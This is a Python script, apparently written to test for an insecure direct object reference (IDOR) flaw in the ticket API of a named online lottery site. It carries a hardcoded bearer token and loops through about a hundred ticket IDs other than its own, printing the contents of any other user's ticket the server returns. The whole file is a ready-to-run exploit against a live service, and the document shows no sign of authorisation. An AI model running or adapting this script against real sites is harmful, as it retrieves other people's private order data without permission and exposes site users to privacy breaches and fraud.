#!/usr/bin/env python3
"""
IDOR test on iLotto ticket/order API
Usage: python3 ilotto_idor.py
"""
import requests

# --- Config ---
BASE_URL = "https://play.ilotto.co.zw/api/v1/tickets/{}"
TOKEN    = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjk3NDMsIm9wZXJhdG9ySWQiOjEsInNpZCI6ImMyNzU1ODUwZmExNjNmNDU4NjdjNmVhZDBmMjcyOTJlZGFiNTk1NjVjNmE4NjE1YWU3NGUwZjFkNDdjMjhiNjMiLCJpYXQiOjE3NzQzNzIwMTYsImV4cCI6MTc3Njk2NDAxNn0.fB7NOUJ8ynDdLi7WYyOX7EjpqFa_hCsqBTLxUZgUxFo"
MY_ID    = 9743
START    = 9700
END      = 9800
# --------------

headers = {
    "User-Agent": "Mozilla/5.0",
    "Authorization": f"Bearer {TOKEN}",
    "X-Requested-With": "XMLHttpRequest"
}

print(f"[*] Sweeping IDs {START} to {END}...")
for ticket_id in range(START, END + 1):
    if ticket_id == MY_ID:
        continue
    url = BASE_URL.format(ticket_id)
    try:
        r = requests.get(url, headers=headers, timeout=5)
        if r.status_code == 200:
            print(f"[!] IDOR HIT — ID {ticket_id}: {r.text[:150]}")
        elif r.status_code not in [404, 403, 401]:
            print(f"[?] ID {ticket_id}: HTTP {r.status_code}")
    except Exception as e:
        print(f"[-] Error at {ticket_id}: {e}")
